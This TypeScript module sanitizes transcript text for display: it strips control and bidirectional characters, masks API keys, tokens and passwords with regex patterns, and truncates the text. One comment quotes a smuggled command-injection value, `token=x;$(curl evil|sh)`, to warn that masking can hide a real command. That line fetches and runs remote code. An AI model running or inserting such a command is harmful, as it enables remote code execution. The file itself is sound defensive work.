// Sanitizing of everything that goes from a transcript to the screen: no control characters, no invisible
// or bidirectional characters, keys and passwords masked, and the length capped. None of this is stored:
// it is only displayed.

// eslint-disable-next-line no-control-regex -- control characters are removed on purpose
const CONTROL_CHARS = /[\u0000-\u0008\u000b\u000c\u000e-\u001f\u007f-\u009f]/g;
/** Invisible and bidi characters (U+200B-U+200F, U+202A-U+202E, U+2066-U+2069, U+FEFF). */
const INVISIBLE_CHARS = /[\u200b-\u200f\u202a-\u202e\u2066-\u2069\ufeff]/g;

/**
 * Common shapes of keys and secrets. A pattern with a capture group keeps that prefix
 * ("Bearer ", "password=") and only hides the value after it.
 */
const SECRET_PATTERNS: readonly RegExp[] = [
  /\bsk-ant-[A-Za-z0-9_-]{8,}/g,
  /\bsk-(?:proj-|live_|test_)?[A-Za-z0-9_-]{20,}/g,
  /\b(?:ghp|gho|ghu|ghs|ghr)_[A-Za-z0-9]{20,}/g,
  /\bgithub_pat_[A-Za-z0-9_]{20,}/g,
  /\bxox[abprs]-[A-Za-z0-9-]{10,}/g,
  /\bAKIA[0-9A-Z]{16}\b/g,
  /\bAIza[0-9A-Za-z_-]{30,}/g,
  /\b(?:rk|pk|sk|whsec)_(?:live|test)_[A-Za-z0-9]{10,}/g,
  /\beyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}/g,
  /-----BEGIN [A-Z ]*PRIVATE KEY-----[\s\S]*?(?:-----END [A-Z ]*PRIVATE KEY-----|$)/g,
  /(\bBearer\s+)[A-Za-z0-9._~+/=-]{12,}/gi,
  // Includes the Spanish words "contraseña" and "clave" because transcripts can be in either language.
  /(\b(?:password|passwd|contraseña|token|secret|api[_-]?key|apikey|clave)\s*[:=]\s*)["']?[^\s"']{6,}/gi,
];

const HIDDEN = '[hidden]';

export function maskSecrets(text: string): string {
  let output = text;
  for (const pattern of SECRET_PATTERNS) {
    output = output.replace(pattern, (_whole: string, prefix?: unknown) =>
      typeof prefix === 'string' ? `${prefix}${HIDDEN}` : HIDDEN,
    );
  }
  return output;
}

export interface Sanitized {
  /** The text ready to display, or null when the input is not a string or nothing is left. */
  readonly text: string | null;
  /**
   * True when what is shown is NOT everything there was: a secret was masked, characters were stripped or the text was
   * cut. Collapsing runs of spaces does not count. Whoever asks a person to approve something must check this: a
   * mask can hide a real command (`token=x;$(curl evil|sh)` is shown as `token=[hidden]`).
   */
  readonly altered: boolean;
}

/** Like `sanitize`, but also says whether what is shown is less than what there was. */
export function sanitizeChecked(text: unknown, max: number, oneLine = false): Sanitized {
  if (typeof text !== 'string') return { text: null, altered: false };
  const stripped = text
    .replace(CONTROL_CHARS, (c) => (c === '\t' || c === '\n' || c === '\r' ? c : ''))
    .replace(INVISIBLE_CHARS, '');
  const masked = maskSecrets(stripped);
  let clean = masked;
  if (oneLine) clean = clean.replace(/\s+/g, ' ');
  clean = clean.trim();
  const altered = stripped.length !== text.length || masked !== stripped;
  if (clean === '') return { text: null, altered };
  if (clean.length > max) return { text: `${clean.slice(0, max - 1)}…`, altered: true };
  return { text: clean, altered };
}

/**
 * Text ready to display: no control or invisible characters, secrets masked, and cut to `max`
 * characters. `oneLine` collapses line breaks and runs of spaces (for single-line labels).
 * Returns null when the input is not a string or nothing is left after cleaning.
 */
export function sanitize(text: unknown, max: number, oneLine = false): string | null {
  return sanitizeChecked(text, max, oneLine).text;
}

/** Would the text be cut with this maximum? */
export function isTruncated(text: string, max: number): boolean {
  return text.length > max;
}
